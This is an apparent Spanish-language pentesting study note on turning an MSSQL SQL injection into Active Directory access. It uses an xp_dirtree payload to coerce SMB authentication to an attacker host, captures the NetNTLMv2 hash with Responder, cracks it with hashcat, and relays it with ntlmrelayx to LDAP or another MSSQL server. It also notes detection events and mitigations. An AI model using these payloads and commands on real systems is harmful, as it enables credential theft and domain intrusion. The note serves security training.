---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Coerción de autenticación vía xp_dirtree: convertir una SQLi en MSSQL en un pie dentro de Active Directory, sin necesidad de sysadmin"
Fecha de actualización: 2026-12-10
Nota previa: "[[10 - MSSQL ejecución de comandos con xp_cmdshell]]"
Nota siguiente: "[[12 - MSSQL lectura de archivos]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
Aunque no podamos ejecutar comandos, una SQLi en MSSQL permite **robar las credenciales de red** de la cuenta de servicio del SQL Server. <mark style="background: #ADCCFFA6;">La técnica es de coerción de autenticación: se obliga al servidor a conectarse a un recurso SMB que controlamos, y al autenticarse nos entrega su hash NetNTLMv2</mark>. Es un puente directo entre una vulnerabilidad web y el dominio de Active Directory.

# La idea: coerción vía SMB

Es común que el servicio de MSSQL corra bajo una cuenta de dominio con acceso a recursos de red. La misma función `xp_dirtree` que usamos para [[09 - Exfiltración Out-of-Band por DNS|OOB por DNS]] sirve aquí, pero apuntando a una ruta UNC SMB en nuestra máquina:

```sql
';EXEC master..xp_dirtree '\\10.10.15.2\myshare', 1, 1;--
```

<mark style="background: #FFB86CA6;">Al intentar listar ese recurso, el servidor se autentica contra nuestro SMB y envía su hash NetNTLMv2</mark>. A diferencia de `xp_cmdshell`, `xp_dirtree` **no requiere `sysadmin`** (es ejecutable por `public` en muchas instalaciones), lo que la hace viable en más escenarios. Alternativas que disparan la misma autenticación: `xp_subdirs`, `xp_fileexist` y `BACKUP DATABASE ... TO DISK='\\10.10.15.2\x'`.

# Qué es realmente el hash NetNTLMv2 (y qué no)

Esto es lo que la mayoría de los apuntes se saltan, y es la causa de la mitad de los errores al intentar usar el hash. <mark style="background: #8000E1A6;">Un NetNTLMv2 **no es** el hash NT de la cuenta</mark>: es la respuesta de un desafío-respuesta, calculada como un HMAC-MD5 sobre el hash NT, un desafío del servidor y datos de la sesión. Consecuencias directas:

- <mark style="background: #FF5582A6;">No sirve para Pass-the-Hash</mark>. Un NetNTLMv2 no se puede "reinyectar" como un hash NT; es de un solo uso, ligado a ese desafío concreto. Quien confunde los dos pierde horas.
- **Sí** se puede crackear offline (recuperas la contraseña, no el hash NT).
- **Sí** se puede *relayear* en tiempo real a otro servicio.

Por eso las dos únicas salidas son crackear o relayear, y la elección depende de la fortaleza de la contraseña.

# Capturar con Responder

[Responder](https://github.com/lgandx/Responder) levanta un servidor SMB falso que captura la autenticación:

```shell-session
$ sudo responder -I tun0
    SMB server   [ON]      <- imprescindible que esté ON
```

Al lanzar el payload, Responder registra el hash:

```shell-session
[SMB] NTLMv2-SSP Username : SQL01\jason
[SMB] NTLMv2-SSP Hash     : jason::SQL01:bd7f162c24a39a0f:94DF80C5ABBA...
```

# Vía 1: crackear el hash

Si la cuenta usa una contraseña débil, se rompe offline con hashcat (modo **5600** para NetNTLMv2):

```shell-session
$ hashcat -m 5600 'jason::SQL01:bd7f162c...' /usr/share/wordlists/rockyou.txt
```

<mark style="background: #FFB86CA6;">Las cuentas de servicio de SQL suelen tener contraseñas reutilizadas o débiles, configuradas hace años y nunca rotadas</mark> — exactamente el perfil que cae en un diccionario. Si la cuenta de servicio es además una cuenta gestionada (`gMSA`) o tiene SPN, entras en territorio de [[26 - Kerberoasting|Kerberoasting]], que es un ataque distinto sobre la misma cuenta.

# Vía 2: NTLM relay (cuando la contraseña es fuerte)

Si el hash no cae al diccionario, se reenvía **en tiempo real** a otro servicio con `ntlmrelayx` (Impacket), ejecutando acciones como esa cuenta sin conocer su contraseña:

```shell-session
$ sudo ntlmrelayx.py -t ldap://dc01 --escalate-user webapp
$ sudo ntlmrelayx.py -t mssql://sql02 -q "SELECT system_user"
```

<mark style="background: #FF5582A6;">La condición que lo hace posible —o lo bloquea— es el *signing*</mark>: el relay a SMB exige que el destino **no** fuerce SMB signing; el relay a LDAP exige que no haya *channel binding* (mitigado por `LdapEnforceChannelBinding`). Objetivos clásicos: otro MSSQL donde la cuenta sea `sysadmin`, o LDAP para añadirte permisos en el dominio. Coerción + relay es una de las cadenas más potentes en redes Windows.

> [!important]+
> Esta técnica es la misma familia que la **coerción de autenticación** en pentesting de Active Directory (PetitPotam, PrinterBug, [[20 - Coerción de autenticación|coerción]]): <mark style="background: #8000E1A6;">una SQLi se convierte así en un punto de entrada al dominio</mark>. Si la cuenta de servicio de MSSQL es privilegiada (algo demasiado frecuente), el hash crackeado o el relay dan acceso lateral o incluso a un controlador de dominio. El detalle del ataque vive en el área de [[Active Directory.base|Active Directory]]; aquí solo importa que la SQLi es el disparador.

> [!warning]+
> Como `xp_dirtree` apunta a una IP/host, esta técnica **solo funciona si hay conectividad SMB saliente** (puerto 445) desde el servidor hasta nosotros —habitual en una red interna durante un pentest, raro desde Internet, donde 445 suele estar filtrado por el perímetro—. Variante para redes donde 445 sale pero no llega a ti: forzar la autenticación a WebDAV (puerto 80/443) con una ruta `\\10.10.15.2@80\x`, si el servicio WebClient está activo.

> [!danger]+ Telemetría
> Una autenticación saliente desde la cuenta de servicio de SQL hacia un host arbitrario es una anomalía de manual: queda un **evento 4624/4648** en el objetivo relay y, si el Blue Team tiene reglas sobre SQL Server originando SMB, salta. Responder y `ntlmrelayx` son herramientas ruidosas por diseño. Ver [[14 - Defensa contra Blind SQL Injection]] y la [[70 - OPSEC de credential access|OPSEC de credential access]] en AD.

Volviendo a la extracción de datos del propio servidor, MSSQL ofrece otra vía para leer ficheros arbitrarios del sistema: [[12 - MSSQL lectura de archivos]].

> [!info]+ Fuentes
> - [Microsoft Learn — `xp_dirtree`](https://learn.microsoft.com/en-us/sql/relational-databases/system-stored-procedures/xp-dirtree-transact-sql) (procedimiento extendido, ejecutable por `public`)
> - [hashcat — example hashes, modo 5600](https://hashcat.net/wiki/doku.php?id=example_hashes) (NetNTLMv2)
> - [Impacket `ntlmrelayx`](https://github.com/fortra/impacket) · [Responder](https://github.com/lgandx/Responder)
